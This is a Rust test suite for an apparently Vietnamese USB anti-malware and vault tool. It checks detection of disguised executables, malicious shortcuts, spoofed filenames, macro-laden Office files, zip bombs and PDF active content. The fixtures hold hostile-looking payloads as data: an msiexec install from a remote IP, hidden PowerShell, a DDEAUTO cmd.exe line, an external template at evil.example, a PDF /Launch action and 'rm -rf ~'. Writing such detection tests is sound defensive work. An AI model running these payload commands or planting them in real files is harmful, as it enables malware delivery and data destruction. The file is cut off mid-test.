//! Comprehensive Adversarial Test Suite for `usbat-core::shield` and `usbat-core::vault`
//! (`USB An Toàn v3.1.0` — Cross-OS Personal Anti-Virus Shield & Vault).

use std::fs;
use std::io::{Cursor, Write};
use std::path::Path;

#[cfg(unix)]
use std::os::unix::fs::PermissionsExt;

use tempfile::tempdir;
use usbat_core::shield::{
    clean_ooxml_filename, disarm_ooxml_bytes, inspect_file_bytes, inspect_filename,
    is_ooxml_extension, ThreatKind, ThreatSeverity,
};
use usbat_core::vault::{
    clean_usb, ensure_personal_keypair, safe_copy_from_usb, scan_usb, seal_usb,
    selftest_hardware_ro, CdrMode, SafeCopyOptions, ScanVerdict,
};
use usbat_core::{QUARANTINE_DIR_NAME, VAULT_MANIFEST_FILENAME, VAULT_SIG_FILENAME};
use zip::write::SimpleFileOptions;
use zip::{CompressionMethod, ZipArchive, ZipWriter};

/// Build a valid minimal Windows PE binary (`MZ` + DOS header with `e_lfanew = 0x40` + `PE\0\0`).
fn build_synthetic_pe_bytes() -> Vec<u8> {
    let mut pe = vec![0u8; 0x80];
    pe[0] = b'M';
    pe[1] = b'Z';
    // e_lfanew at 0x3C = 0x40
    pe[0x3C..0x40].copy_from_slice(&0x40u32.to_le_bytes());
    pe[0x40..0x44].copy_from_slice(b"PE\0\0");
    pe
}

/// Build a synthetic Windows `.lnk` binary with valid Shell Link CLSID + payload bytes.
fn build_synthetic_lnk(payload: &[u8]) -> Vec<u8> {
    let mut lnk = Vec::with_capacity(76 + payload.len());
    // HeaderSize = 0x0000004C
    lnk.extend_from_slice(&[0x4C, 0x00, 0x00, 0x00]);
    // LinkCLSID = 00021401-0000-0000-C000-000000000046
    lnk.extend_from_slice(&[
        0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x46,
    ]);
    // Pad rest of 76-byte ShellLinkHeader
    lnk.resize(76, 0u8);
    lnk.extend_from_slice(payload);
    lnk
}

fn encode_utf16le(s: &str) -> Vec<u8> {
    let mut out = Vec::with_capacity(s.len() * 2);
    for u in s.encode_utf16() {
        out.extend_from_slice(&u.to_le_bytes());
    }
    out
}

/// Build a realistic weaponized OOXML `.docm` containing:
/// - `word/vbaProject.bin` + `word/vbaData.xml`
/// - `word/activeX/activeX1.xml` + `word/activeX/activeX1.bin`
/// - `word/embeddings/oleObject1.bin`
/// - `TargetMode="External"` template injection in `word/_rels/document.xml.rels`
/// - `DDEAUTO` command in `word/document.xml`
/// - Macro-enabled `[Content_Types].xml`
fn build_weaponized_docm_bytes() -> Vec<u8> {
    let mut cursor = Cursor::new(Vec::new());
    {
        let mut writer = ZipWriter::new(&mut cursor);
        let opts = SimpleFileOptions::default().compression_method(CompressionMethod::Deflated);

        let content_types = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>
  <Override PartName="/word/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.styles+xml"/>
  <Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>
  <Override PartName="/word/vbaData.xml" ContentType="application/vnd.ms-word.vbaData+xml"/>
  <Override PartName="/word/activeX/activeX1.xml" ContentType="application/vnd.ms-office.activeX+xml"/>
</Types>"#;

        let root_rels = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>"#;

        let doc_rels = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>
  <Relationship Id="rId2" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>
  <Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/payload.dotm" TargetMode="External"/>
  <Relationship Id="rId4" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="embeddings/oleObject1.bin"/>
  <Relationship Id="rId5" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/control" Target="activeX/activeX1.xml"/>
</Relationships>"#;

        let doc_xml = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p><w:r><w:t>Bao cao tai chinh quy 4</w:t></w:r></w:p>
    <w:p><w:r><w:instrText>DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc.exe"</w:instrText></w:r></w:p>
  </w:body>
</w:document>"#;

        let styles_xml = r#"<?xml version="1.0" encoding="UTF-8"?><w:styles xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"/>"#;

        let entries: &[(&str, &[u8])] = &[
            ("[Content_Types].xml", content_types.as_bytes()),
            ("_rels/.rels", root_rels.as_bytes()),
            ("word/_rels/document.xml.rels", doc_rels.as_bytes()),
            ("word/document.xml", doc_xml.as_bytes()),
            ("word/styles.xml", styles_xml.as_bytes()),
            ("word/vbaProject.bin", b"\xD0\xCF\x11\xE0FAKE_VBA_MACRO_STREAM"),
            ("word/vbaData.xml", b"<wne:vbaSuppData/>"),
            ("word/activeX/activeX1.xml", b"<ax:ocx/>"),
            ("word/activeX/activeX1.bin", b"FAKE_ACTIVEX_BLOB"),
            ("word/embeddings/oleObject1.bin", b"FAKE_OLE_EXPLOIT_PAYLOAD"),
        ];

        for &(name, data) in entries {
            writer.start_file(name, opts).unwrap();
            writer.write_all(data).unwrap();
        }
        writer.finish().unwrap();
    }
    cursor.into_inner()
}

/// Build a synthetic high-ratio Zip Bomb (> 12 MiB of zeroes compressed to ~12 KiB -> ratio ~1000:1).
fn build_synthetic_zip_bomb() -> Vec<u8> {
    let mut cursor = Cursor::new(Vec::new());
    {
        let mut writer = ZipWriter::new(&mut cursor);
        let opts = SimpleFileOptions::default().compression_method(CompressionMethod::Deflated);
        writer.start_file("bomb.txt", opts).unwrap();
        let chunk = vec![0u8; 1024 * 1024]; // 1 MiB zeroes
        for _ in 0..12 {
            writer.write_all(&chunk).unwrap();
        }
        writer.finish().unwrap();
    }
    cursor.into_inner()
}

#[test]
fn detects_disguised_pe_elf_and_macho_executables_by_magic_bytes() {
    // 1. Windows PE disguised as BaoCao.pdf
    let pe_findings = inspect_file_bytes("BaoCao.pdf", &build_synthetic_pe_bytes());
    let pe = pe_findings
        .iter()
        .find(|f| f.kind == ThreatKind::ExecutableBinary)
        .expect("Disguised PE must be detected as ExecutableBinary");
    assert_eq!(pe.severity, ThreatSeverity::Critical);
    assert_eq!(pe.detected_magic.as_deref(), Some("PE/Windows"));
    assert!(pe.quarantine_recommended);

    // 2. Linux ELF disguised as image.jpg
    let elf_bytes = b"\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    let elf_findings = inspect_file_bytes("photos/image.jpg", elf_bytes);
    let elf = elf_findings
        .iter()
        .find(|f| f.kind == ThreatKind::ExecutableBinary)
        .expect("Disguised ELF must be detected");
    assert_eq!(elf.severity, ThreatSeverity::Critical);
    assert_eq!(elf.detected_magic.as_deref(), Some("ELF/Linux"));
    assert!(elf.quarantine_recommended);

    // 3. macOS Mach-O (all 6 valid Mach-O / Universal Fat magic headers with realistic nfat_arch=2)
    let macho_payloads: &[([u8; 4], [u8; 4])] = &[
        ([0xFE, 0xED, 0xFA, 0xCE], [0; 4]),
        ([0xCE, 0xFA, 0xED, 0xFE], [0; 4]),
        ([0xFE, 0xED, 0xFA, 0xCF], [0; 4]),
        ([0xCF, 0xFA, 0xED, 0xFE], [0; 4]),
        ([0xCA, 0xFE, 0xBA, 0xBE], [0x00, 0x00, 0x00, 0x02]),
        ([0xBE, 0xBA, 0xFE, 0xCA], [0x02, 0x00, 0x00, 0x00]),
    ];
    for (magic, hdr_rest) in macho_payloads {
        let mut payload = magic.to_vec();
        payload.extend_from_slice(hdr_rest);
        payload.extend_from_slice(&[0u8; 24]);
        let findings = inspect_file_bytes("docs/notes.txt", &payload);
        let macho = findings
            .iter()
            .find(|f| f.kind == ThreatKind::ExecutableBinary)
            .expect("Disguised Mach-O must be detected");
        assert_eq!(macho.severity, ThreatSeverity::Critical);
        assert_eq!(macho.detected_magic.as_deref(), Some("Mach-O/macOS"));
    }
}

#[test]
fn detects_raspberry_robin_lnk_lolbins_ascii_and_utf16le() {
    // ASCII payload calling cmd.exe + msiexec
    let lnk_ascii = build_synthetic_lnk(b"C:\\Windows\\System32\\cmd.exe /c msiexec /q /i http://1.2.3.4/x");
    let findings_ascii = inspect_file_bytes("Folder.lnk", &lnk_ascii);
    let f_ascii = findings_ascii
        .iter()
        .find(|f| f.kind == ThreatKind::MaliciousShortcutLnk)
        .expect("ASCII LOLBin .lnk must be detected");
    assert_eq!(f_ascii.severity, ThreatSeverity::Critical);
    assert_eq!(f_ascii.detected_magic.as_deref(), Some("LNK/Windows"));
    assert!(f_ascii.detail_vi.contains("cmd.exe"));
    assert!(f_ascii.detail_vi.contains("msiexec"));
    assert!(f_ascii.quarantine_recommended);

    // Odd-byte-offset UTF-16LE payload calling powershell (classic LNK StringData alignment!)
    let mut odd_utf16 = vec![0xAA]; // force odd alignment
    odd_utf16.extend_from_slice(&encode_utf16le("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -enc AAAA"));
    let lnk_utf16 = build_synthetic_lnk(&odd_utf16);
    let findings_utf16 = inspect_file_bytes("Documents.lnk", &lnk_utf16);
    let f_utf16 = findings_utf16
        .iter()
        .find(|f| f.kind == ThreatKind::MaliciousShortcutLnk)
        .expect("UTF-16LE LOLBin .lnk must be detected");
    assert_eq!(f_utf16.severity, ThreatSeverity::Critical);
    assert!(f_utf16.detail_vi.contains("powershell"));

    // Plain .lnk without LOLBin is still High and quarantine-recommended
    let plain_lnk = build_synthetic_lnk(b"D:\\Docs\\Hello.txt");
    let findings_plain = inspect_file_bytes("Shortcut.lnk", &plain_lnk);
    let f_plain = findings_plain
        .iter()
        .find(|f| f.kind == ThreatKind::MaliciousShortcutLnk)
        .unwrap();
    assert_eq!(f_plain.severity, ThreatSeverity::High);
    assert!(f_plain.quarantine_recommended);
}

#[test]
fn detects_unicode_bidi_and_double_extension_spoofing_and_cross_os_scripts() {
    // Unicode BiDi RLO (U+202E) spoofing: appears as "tailieuexe.pdf" to user
    let bidi_name = "tailieu\u{202e}fdp.exe";
    let bidi_findings = inspect_filename(bidi_name);
    assert!(bidi_findings
        .iter()
        .any(|f| f.kind == ThreatKind::BidiFilenameSpoof && f.severity == ThreatSeverity::Critical));
    assert!(bidi_findings
        .iter()
        .any(|f| f.kind == ThreatKind::ExecutableBinary && f.severity == ThreatSeverity::Critical));

    // Double-extension spoofs
    for spoof in [
        "HopDong.pdf.exe",
        "ThuMuc.docx.lnk",
        "AnhGiaDinh.jpg.scr",
        "BangLuong.xlsx.bat",
    ] {
        let findings = inspect_filename(spoof);
        assert!(
            findings.iter().any(|f| {
                f.kind == ThreatKind::DoubleExtensionSpoof
                    && f.severity == ThreatSeverity::Critical
                    && f.quarantine_recommended
            }),
            "Expected DoubleExtensionSpoof on '{}', got {:?}",
            spoof,
            findings
        );
    }

    // Cross-OS scripts & shebang disguised as .txt
    for script in [
        "run.ps1",
        "worm.vbs",
        "dropper.hta",
        "install.sh",
        "open.command",
        "launcher.desktop",
        "payload.app",
    ] {
        let findings = inspect_filename(script);
        assert!(
            findings.iter().any(|f| {
                f.kind == ThreatKind::DangerousScript
                    && f.severity == ThreatSeverity::High
                    && f.quarantine_recommended
            }),
            "Expected DangerousScript for '{}'",
            script
        );
    }

    let shebang_findings = inspect_file_bytes("readme.txt", b"#!/bin/bash\nrm -rf ~\n");
    assert!(shebang_findings.iter().any(|f| {
        f.kind == ThreatKind::DangerousScript
            && f.detected_magic.as_deref() == Some("Shebang/Script")
    }));

    // Clean USB An Toàn root AUTORUN.INF passes; malicious AUTORUN.INF fails critically!
    let clean_autorun = b"[AutoRun]\r\nicon=ATTT.ico\r\nlabel=USB_ANTOAN\r\n";
    assert!(inspect_file_bytes("AUTORUN.INF", clean_autorun).is_empty());

    let evil_autorun = b"[AutoRun]\r\nopen=malware.exe\r\n";
    let evil_autorun_findings = inspect_file_bytes("AUTORUN.INF", evil_autorun);
    assert!(evil_autorun_findings
        .iter()
        .any(|f| f.kind == ThreatKind::DangerousScript && f.severity == ThreatSeverity::Critical));
}

#[test]
fn detects_and_cleanly_disarms_weaponized_ooxml_docm() {
    assert!(is_ooxml_extension(Path::new("BaoCao.docm")));
    assert_eq!(clean_ooxml_filename("BaoCao.docm"), "BaoCao.docx");

    let weaponized = build_weaponized_docm_bytes();

    // 1. Shield inspection MUST detect VBA, ActiveX, OLE, External Relationship, and DDEAUTO
    let findings = inspect_file_bytes("BaoCao.docm", &weaponized);
    let office = findings
        .iter()
        .find(|f| f.kind == ThreatKind::OfficeMacroOrActive)
        .expect("Weaponized .docm must be flagged as OfficeMacroOrActive");
    assert_eq!(office.severity, ThreatSeverity::High);
    assert!(office.disarmable_ooxml);
    assert!(office.detail_vi.contains("vbaProject.bin"));
    assert!(office.detail_vi.contains("External Relationship"));
    assert!(office.detail_vi.contains("OLE/Embedding"));

    // 2. Pure-Rust OOXML Disarmer strips ALL malicious parts cleanly
    let disarmed = disarm_ooxml_bytes(&weaponized, "docm").expect("Disarm must succeed");
    assert!(disarmed.converted_macro_extension);
    assert_eq!(disarmed.stripped_external_rels, 1);
    assert!(disarmed
        .removed_parts
        .iter()
        .any(|p| p.eq_ignore_ascii_case("word/vbaProject.bin")));
    assert!(disarmed
        .removed_parts
        .iter()
        .any(|p| p.eq_ignore_ascii_case("word/embeddings/oleObject1.bin")));
    assert!(disarmed
        .removed_parts
        .iter()
        .any(|p| p.to_ascii_lowercase().contains("activex")));

    // 3. Output .docx opens as valid ZIP with 0 macros, 0 OLE, 0 ActiveX, 0 external rels, clean Content-Types
    let mut archive = ZipArchive::new(Cursor::new(&disarmed.clean_bytes))
        .expect("Disarmed .docx must be a valid ZIP archive");
    let mut names = Vec::new();
    for i in 0..archive.len() {
        let mut entry = archive.by_index(i).unwrap();
        let name = entry.name().to_string();
        let mut text = String::new();
        let _ = std::io::Read::read_to_string(&mut entry, &mut text);
        if name == "[Content_Types].xml" {
            assert!(!text.contains("macroEnabled"), "macroEnabled MIME must be rewritten");
            assert!(text.contains("wordprocessingml.document.main+xml"));
            assert!(!text.contains("vbaProject.bin"));
        }
        if name.ends_with(".rels") {
            assert!(!text.contains("TargetMode=\"External\""), "External rel must be stripped");
            assert!(!text.contains("vbaProject.bin"));
            assert!(!text.contains("oleObject1.bin"));
        }
        if name == "word/document.xml" {
            // Original document body text is preserved!
            assert!(text.contains("Bao cao tai chinh quy 4"));
            assert!(!text.to_ascii_lowercase().contains("ddeauto"));
        }
        names.push(name);
    }
    assert!(!names.iter().any(|n| n.to_ascii_lowercase().contains("vbaproject")));
    assert!(!names.iter().any(|n| n.to_ascii_lowercase().contains("activex")));
    assert!(!names.iter().any(|n| n.to_ascii_lowercase().contains("embeddings/")));

    // 4. Re-inspecting disarmed output saved as .docx MUST return ZERO findings!
    let post_findings = inspect_file_bytes("BaoCao.docx", &disarmed.clean_bytes);
    assert!(
        post_findings.is_empty(),
        "Expected 0 findings after OOXML disarm, got: {:?}",
        post_findings
    );
}

#[test]
fn detects_zip_bomb_and_pdf_active_content_and_blocks_in_safe_copy() {
    let usb_dir = tempdir().unwrap();
    let dest_dir = tempdir().unwrap();

    // 1. Zip Bomb (12 MiB zero-filled entry -> >1000:1 ratio)
    let zip_bomb = build_synthetic_zip_bomb();
    let bomb_findings = inspect_file_bytes("bomb.zip", &zip_bomb);
    assert!(bomb_findings.iter().any(|f| {
        f.kind == ThreatKind::ZipBombOrEncrypted
            && f.severity == ThreatSeverity::Critical
            && f.quarantine_recommended
    }));
    assert!(
        disarm_ooxml_bytes(&zip_bomb, "docx").is_err(),
        "disarm_ooxml_bytes MUST reject zip bombs before extracting"
    );

    // 2. Malicious PDF with /JavaScript, /OpenAction, /Launch
    let evil_pdf = b"%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert('pwn')) >> /AA << /O << /S /Launch /F (cmd.exe) >> >> >> endobj\n%%EOF\n";
    let pdf_findings = inspect_file_bytes("Invoice.pdf", evil_pdf);
    let pdf_f = pdf_findings
        .iter()
        .find(|f| f.kind == ThreatKind::PdfActiveContent)
        .expect("PDF active content must be detected");
    assert_eq!(pdf_f.severity, ThreatSeverity::High);
    assert!(pdf_f.detail_vi.contains("/JavaScript"));
    assert!(pdf_f.detail_vi.contains("/OpenAction"));
    assert!(pdf_f.detail_vi.contains("/Launch"));

    // 3. Clean benign PDF
    let clean_pdf = b"%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n%%EOF\n";
    assert!(inspect_file_bytes("Clean.pdf", clean_pdf).is_empty());

    // Populate simulated USB and run safe_copy_from_usb
    fs::write(usb_dir.path().join("bomb.zip"), &zip_bomb).unwrap();
    fs::write(usb_dir.path().join("Invoice.pdf"), evil_pdf).unwrap();
    fs::write(usb_dir.path().join("Clean.pdf"), clean_pdf).unwrap();
    fs::write(usb_dir.path().join("MacroDoc.docm"), build_weaponized_docm_bytes()).unwrap();

    let copy_report =
        safe_copy_from_usb(usb_dir.path(), dest_dir.path(), &SafeCopyOptions::default()).unwrap();
    assert_eq!(copy_report.copied_count, 1); // Clean.pdf
    assert_eq!(copy_report.disarmed_count, 1); // MacroDoc.docm -> MacroDoc.docx
    assert_eq!(copy_report.blocked_count, 2); // bomb.zip + Invoice.pdf

    assert!(dest_dir.path().join("Clean.pdf").exists());
    assert!(dest_dir.path().join("MacroDoc.docx").exists());
    assert!(!dest_dir.path().join("MacroDoc.docm").exists());
    assert!(!dest_dir.path().join("bomb.zip").exists());
    assert!(!dest_dir.path().join("Invoice.pdf").exists());

    // Verify copied MacroDoc.docx has 0 findings!
    let disarmed_bytes = fs::read(dest_dir.path().join("MacroDoc.docx")).unwrap();
    assert!(inspect_file_bytes("MacroDoc.docx", &disarmed_bytes).is_empty());

    // Verify CdrMode::None still blocks macro-laden Office documents fail-closed
    let dest_none = tempdir().unwrap();
    let none_opts = SafeCopyOptions {
        cdr_mode: CdrMode::None,
        block_pdf_active: true,
        verifying_key_hex: None,
    };
    let none_report = safe_copy_from_usb(usb_dir.path(), dest_none.path(), &none_opts).unwrap();
    assert_eq!(none_report.copied_count, 1);
    assert_eq!(none_report.disarmed_count, 0);
    assert_eq!(none_report.blocked_count, 3);
}

#[test]
fn full_cross_os_personal_lifecycle_seal_tamper_scan_clean_and_safe_copy() {
    let key_dir = tempdir().unwrap();
    let usb_dir = tempdir().unwrap();
    let dest_dir = tempdir().unwrap();

    // 1. Auto-create personal Ed25519 keypair (0600 on Unix) & verify idempotent reload
    let kp1 = ensure_personal_keypair(Some(key_dir.path())).unwrap();
    assert!(kp1.newly_created);
    assert!(kp1.private_key_path.exists());
    assert!(kp1.public_key_path.exists());
    #[cfg(unix)]
    {
        let mode = fs::metadata(&kp1.private_key_path).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o600, "personal.key must have 0600 permissions on Unix");
    }

    let kp2 = ensure_personal_keypair(Some(key_dir.path())).unwrap();
    assert!(!kp2.newly_created);
    assert_eq!(kp1.signing_key_hex, kp2.signing_key_hex);
    assert_eq!(kp1.verifying_key_hex, kp2.verifying_key_hex);

    // 2. Populate clean user files (nested folders + clean document)
    fs::create_dir_all(usb_dir.path().join("DuLieu/HopDong")).unwrap();
    fs::write(usb_dir.path().join("report.txt"), b"Du lieu goc ban dau 2026").unwrap();
    fs::write(
        usb_dir.path().join("DuLieu/HopDong/notes.txt"),
        b"Ghi chu hop dong an toan",
    )
    .unwrap();

    // Verify seal_usb refuses to seal if malware is present (force_with_warnings = false)
    fs::write(usb_dir.path().join("temp_dropper.exe"), build_synthetic_pe_bytes()).unwrap();
    let refused = seal_usb(usb_dir.path(), &kp1.signing_key_hex, "USB_CA_NHAN", false).unwrap();
    assert!(!refused.sealed);
    assert!(!refused.threats_found.is_empty());
    assert!(!usb_dir.path().join(VAULT_MANIFEST_FILENAME).exists());
    fs::remove_file(usb_dir.path().join("temp_dropper.exe")).unwrap();

    // 3. Seal clean USB -> writes Ed25519-signed usbat-vault.json + usbat-vault.sig
    let seal = seal_usb(usb_dir.path(), &kp1.signing_key_hex, "USB_CA_NHAN", false).unwrap();
    assert!(seal.sealed);
    assert_eq!(seal.files_sealed, 2);
    assert!(usb_dir.path().join(VAULT_MANIFEST_FILENAME).exists());
    assert!(usb_dir.path().join(VAULT_SIG_FILENAME).exists());

    // Initial scan is 100% Clean with valid Ed25519 signature
    let clean_scan = scan_usb(usb_dir.path(), Some(&kp1.verifying_key_hex)).unwrap();
    assert_eq!(clean_scan.verdict, ScanVerdict::Clean);
    assert!(clean_scan.manifest_present);
    assert_eq!(clean_scan.manifest_signature_valid, Some(true));
    assert!(clean_scan.findings.is_empty());

    // 4. Simulate infected foreign host:
    //    - Drops Raspberry Robin Folder.lnk calling cmd.exe
    //    - Drops fake PE disguised as BaoCaoGia.pdf
    //    - Drops weaponized Macro.docm
    //    - Modifies sealed report.txt (ransomware tamper!)
    fs::write(
        usb_dir.path().join("Folder.lnk"),
        build_synthetic_lnk(b"cmd.exe /c powershell -w hidden -c evil"),
    )
    .unwrap();
    fs::write(usb_dir.path().join("BaoCaoGia.pdf"), build_synthetic_pe_bytes()).unwrap();
    fs::write(
        usb_dir.path().join("DuLieu/Macro.docm"),
        build_weaponized_docm_bytes(),
    )
    .unwrap();
    fs::write(usb_dir.path().join("report.txt"), b"ENCRYPTED_BY_RANSOMWARE_XXX").unwrap();

    // 5. scan_usb MUST return Tampered with exact threat & tamper findings
    let infected_scan = scan_usb(usb_dir.path(), Some(&kp1.verifying_key_hex)).unwrap();
    assert_eq!(infected_scan.verdict, ScanVerdict::Tampered);
    assert_eq!(infected_scan.manifest_signature_valid, Some(true));
    assert!(infected_scan.findings.iter().any(|f| {
        f.relative_path == "Folder.lnk"
            && f.kind == ThreatKind::MaliciousShortcutLnk
            && f.severity == ThreatSeverity::Critical
    }));
    assert!(infected_scan.findings.iter().any(|f| {
        f.relative_path == "BaoCaoGia.pdf"
            && f.kind == ThreatKind::ExecutableBinary
            && f.detected_magic.as_deref() == Some("PE/Windows")
    }));
    assert!(infected_scan.findings.iter().any(|f| {
        f.relative_path == "report.txt" && f.kind == ThreatKind::ModifiedOrRansomwareFile
    }));
    assert!(infected_scan.findings.iter().any(|f| {
        f.relative_path == "Folder.lnk" && f.kind == ThreatKind::InjectedUnauthorizedFile
    }));

    // 6. clean_usb quarantines all injected/malware files with extensions stripped & non-executable
    let clean_rep = clean_usb(usb_dir.path(), Some(&kp1.verifying_key_hex)).unwrap();
    // Folder.lnk, BaoCaoGia.pdf, and DuLieu/Macro.docm (unauthorized after seal) are quarantined!
    assert_eq!(clean_rep.quarantined_count, 3);
    assert!(!usb_dir.path().join("Folder.lnk").exists());
    assert!(!usb_dir.path().join("BaoCaoGia.pdf").exists());
    assert!(!usb_dir.path().join("DuLieu/Macro.docm").exists());
    // report.txt is STILL modified vs sealed manifest, so post_scan_verdict remains Tampered
    assert_eq!(clean_rep.post_scan_verdict, ScanVerdict::Tampered);

    // Inspect quarantine directory: every quarantined file ends in `.quarantined`, NOT `.lnk`/`.pdf`/`.exe`
    for action in &clean_rep.actions {
        if action.action == "QUARANTINED" {
            let dest_rel = action.destination.as_ref().unwrap();
            assert!(dest_rel.starts_with(QUARANTINE_DIR_NAME));
            assert!(dest_rel.ends_with(".quarantined"));
            assert!(!dest_rel.ends_with(".lnk"));
            assert!(!dest_rel.ends_with(".exe"));
            let abs_q = usb_dir.path().join(dest_rel);
            assert!(abs_q.exists());
            #[cfg(unix)]
            {
                let mode = fs::metadata(&abs_q).unwrap().permissions().mode() & 0o777;
                assert_eq!(mode, 0o400, "Quarantined file must have 0400 (no exec/write) on Unix");
            }
        }
    }

    // 7. Re-drop a weaponized .docm and an .exe, then run safe_copy_from_usb -> copies ONLY clean/disarmed docs!
    fs::write(
        usb_dir.path().join("DuLieu/HopDong/BangBaoGia.docm"),
        build_weaponized_docm_bytes(),
    )
    .unwrap();
    fs::write(usb_dir.path().join("dropper.exe"), build_synthetic_pe_bytes()).unwrap();

    let safe_rep =
        safe_copy_from_usb(usb_dir.path(), dest_dir.path(), &SafeCopyOptions::default()).unwrap();
    assert_eq!(safe_rep.blocked_count, 1); // dropper.exe
    assert_eq!(safe_rep.disarmed_count, 1); // DuLieu/HopDong/BangBaoGia.docm -> .docx
    assert_eq!(safe_rep.copied_count, 2); // report.txt + DuLieu/HopDong/notes.txt
    assert!(!dest_dir.path().join("dropper.exe").exists());
    assert!(dest_dir.path().join("DuLieu/HopDong/notes.txt").exists());
    assert!(dest_dir
        .path()
        .join("DuLieu/HopDong/BangBaoGia.docx")
        .exists());

    // 8. Flip 1 byte in usbat-vault.json -> Ed25519 catches TamperedVaultManifest immediately!
    let manifest_path = usb_dir.path().join(VAULT_MANIFEST_FILENAME);
    let mut raw_manifest = fs::read(&manifest_path).unwrap();
    raw_manifest[5] ^= 0x01;
    fs::write(&manifest_path, raw_manifest).unwrap();

    let tampered_manifest_scan = scan_usb(usb_dir.path(), Some(&kp1.verifying_key_hex)).unwrap();
    assert_eq!(tampered_manifest_scan.verdict, ScanVerdict::Tampered);
    assert_eq!(tampered_manifest_scan.manifest_signature_valid, Some(false));
    assert!(tampered_manifest_scan
        .findings
        .iter()
        .any(|f| f.kind == ThreatKind::TamperedVaultManifest));
}

#[test]
fn selftest_hardware_ro_distinguishes_writable_and_readonly_mounts() {
    let dir = tempdir().unwrap();

    // 1. Writable directory -> is_hardware_readonly == false, probe cleaned up
    let writable_rep = selftest_hardware_ro(dir.path());
    assert!(!writable_rep.is_hardware_readonly);
    assert!(!dir.path().join(".usbat_ro_probe.tmp").exists());

    // 2. Read-only directory (Unix 0555) -> is_hardware_readonly == true
    #[cfg(unix)]
    {
        let ro_dir = dir.path().join("ro_mount");
        fs::create_dir(&ro_dir).unwrap();
        fs::set_permissions(&ro_dir, fs::Permissions::from_mode(0o555)).unwrap();

        let ro_rep = selftest_hardware_ro(&ro_dir);
        assert!(
            ro_rep.is_hardware_readonly,
            "Read-only mount should report is_hardware_readonly=true: {:?}",
            ro_rep
        );

        // Restore write permission so tempdir cleanup succeeds cleanly
        let _ = fs::set_permissions(&ro_dir, fs::Permissions::from_mode(0o755));
    }
}

/// Synthesize a ZIP with general-purpose encryption bit (bit 0) set in local & central headers.
fn build_synthetic_encrypted_zip() -> Vec<u8> {
    let mut cursor = Cursor::new(Vec::new());
    {
        let mut writer = ZipWriter::new(&mut cursor);
        let opts = SimpleFileOptions::default().compression_method(CompressionMethod::Stored);
        writer.start_file("secret.txt", opts).unwrap();
        writer.write_all(b"encrypted_dummy_payload").unwrap();
        writer.finish().unwrap();
    }
    let mut bytes = cursor.into_inner();
    // Set bit 0 (encrypted) in local file header general-purpose flags (offset 6)
    bytes[6] |= 0x01;
    // Set bit 0 in central directory file header general-purpose flags (offset +8 after PK\x01\x02)
    if let Some(pos) = bytes.windows(4).position(|w| w == b"PK\x01\x02") {
        bytes[pos + 8] |= 0x01;
    }
    bytes
}

#[test]
fn detects_encrypted_zip_deleted_sealed_file_bidi_quarantine_and_blocks_symlinks() {
    // 1. Encrypted ZIP detected as ZipBombOrEncrypted (Medium) and rejected by disarm & safe_copy
    let enc_zip = build_synthetic_encrypted_zip();
    let enc_findings = inspect_file_bytes("archive.zip", &enc_zip);
    assert!(enc_findings.iter().any(|f| {
        f.kind == ThreatKind::ZipBombOrEncrypted && f.severity == ThreatSeverity::Medium
    }));
    assert!(disarm_ooxml_bytes(&enc_zip, "docx").is_err());

    let key_dir = tempdir().unwrap();
    let usb_dir = tempdir().unwrap();
    let dest_dir = tempdir().unwrap();
    let kp = ensure_personal_keypair(Some(key_dir.path())).unwrap();

    fs::write(usb_dir.path().join("keep.txt"), b"clean").unwrap();
    fs::write(usb_dir.path().join("to_delete.txt"), b"important").unwrap();
    let sealed = seal_usb(usb_dir.path(), &kp.signing_key_hex, "TEST", false).unwrap();
    assert!(sealed.sealed);

    // 2. Delete a sealed file -> scan_usb detects DeletedSealedFile & Tampered
    fs::remove_file(usb_dir.path().join("to_delete.txt")).unwrap();
    let scan_del = scan_usb(usb_dir.path(), Some(&kp.verifying_key_hex)).unwrap();
    assert_eq!(scan_del.verdict, ScanVerdict::Tampered);
    assert!(scan_del.findings.iter().any(|f| {
        f.relative_path == "to_delete.txt" && f.kind == ThreatKind::DeletedSealedFile
    }));

    // 3. BiDi spoofed file quarantined with U+202E and .exe extension completely stripped
    let bidi_name = "tailieu\u{202e}fdp.exe";
    fs::write(usb_dir.path().join(bidi_name), b"not even pe").unwrap();
    let cleaned = clean_usb(usb_dir.path(), Some(&kp.verifying_key_hex)).unwrap();
    assert_eq!(cleaned.quarantined_count, 1);
    let q_dest = cleaned.actions[0].destination.as_ref().unwrap();
    assert!(!q_dest.contains('\u{202e}'));
